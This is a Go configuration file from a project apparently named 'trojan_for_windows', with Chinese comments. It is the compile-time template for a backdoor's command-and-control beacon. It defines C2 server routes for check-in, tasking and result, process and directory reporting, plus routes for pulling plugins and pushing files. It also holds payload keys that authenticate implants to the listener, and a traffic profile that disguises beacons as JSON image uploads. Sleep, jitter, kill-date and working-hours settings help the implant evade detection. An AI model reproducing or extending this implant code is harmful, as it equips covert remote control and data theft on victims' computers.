package config

import "trojan_for_windows/profile"

// 编译时由端点写入的模板，字段顺序与 internal/httpworker/builder 的 genConfigHTTP 一致。

// FILE_TRANSPORT 是文件收发的传输方式（"http" / "ws"）：编译期定死，
// 产物里只有所选传输的一条收发路径。
const FILE_TRANSPORT = "ws"

var YUN = ""
var SERVER = "127.0.0.1"
var PORT = "27001"

// API 控制面（端点）随机路由：
// 0 上线 1 心跳取任务 2 结果回报 3 进程回报 4 预留槽位 5 目录回报
//
// 下标 4 是预留槽位：超级终端不由传输控制面承载，后门收到 0xB3 任务后
// 直连任务内容指定的独立终端节点（pty_worker）建立会话。槽位保留以维持
// 下标布局不变，任何传输的控制面都不在该下标挂载。
var API = [6]string{}

// RAPI 数据面（默认资源中心）随机路由：
// 0 拉取对象 1 拉取插件 2 推送文件 3 HTTP 拉取 4 HTTP 推送
//
// RSERVER/RPORT 是编译期指定的默认资源中心；任务内容里带了地址时以任务为准。
var RSERVER = ""
var RPORT = ""
var RAPI = [7]string{}

// RSA_PUBLIC_KEY 与 BEACON_SALT 由 http_bind_worker 在编译期写入。
var RSA_PUBLIC_KEY = ""
var BEACON_SALT = ""

// PAYLOAD_SALT 与 PAYLOAD_KEY 由 http_bind_worker 在编译期写入：
// PAYLOAD_SALT 是这份产物的载荷标识（每次编译都不同），
// PAYLOAD_KEY 是监听器用监听器秘密从载荷标识派生出的载荷密钥。
// 握手上报载荷标识并附上载荷证明，监听器据此确认"客户端是我发出去的那份载荷"。
var PAYLOAD_SALT = ""
var PAYLOAD_KEY = ""

// PROFILE 是控制面可塑形配置；编译期由 builder 整体重写。
var PROFILE = profile.Profile{
	Name:                   "default",
	MountPrefix:            "/api/v1",
	Method:                 "POST",
	UserAgent:              "Mozilla/5.0",
	ContentType:            "application/json",
	Headers:                map[string]string{},
	TimeoutSeconds:         30,
	HostHeader:             "",
	ProxyMode:              "none",
	ProxyURL:               "",
	RequestUserField:       "username",
	RequestDataField:       "image",
	ResponseUserField:      "username",
	ResponseDataField:      "image",
	MsgField:               "msg",
	StatusField:            "status",
	Encoding:               "base64",
	PaddingMaxBytes:        0,
	ResponseHeaders:        map[string]string{},
	StatusOK:               200,
	StatusError:            400,
	StatusInvalidSession:   401,
	TLSEnabled:             false,
	TLSServerName:          "",
	TLSPinSHA256:           "",
	CryptoIDHeader:         "X-Beacon-Id",
	CryptoHandshakeHeader:  "X-Beacon-Handshake",
	TimestampSkewSeconds:   300,
	SleepSeconds:           10,
	JitterPercent:          20,
	MaxRetry:               5,
	RetryBackoffSeconds:    5,
	RetryBackoffMaxSeconds: 300,
	KillUnix:               0,
	WorkStartMin:           0,
	WorkEndMin:             0,
	WorkDaysMask:           0,
	OutOfHoursSleepSeconds: 300,

	RequestExtraFields: map[string]string{},

	AliveSuffixes:     []string{},
	HeartbeatSuffixes: []string{},
	ResultSuffixes:    []string{},
	ProcessSuffixes:   []string{},
	FileDirSuffixes:   []string{},

	HeartbeatMethodGET:  false,
	HeartbeatQueryField: "q",
}
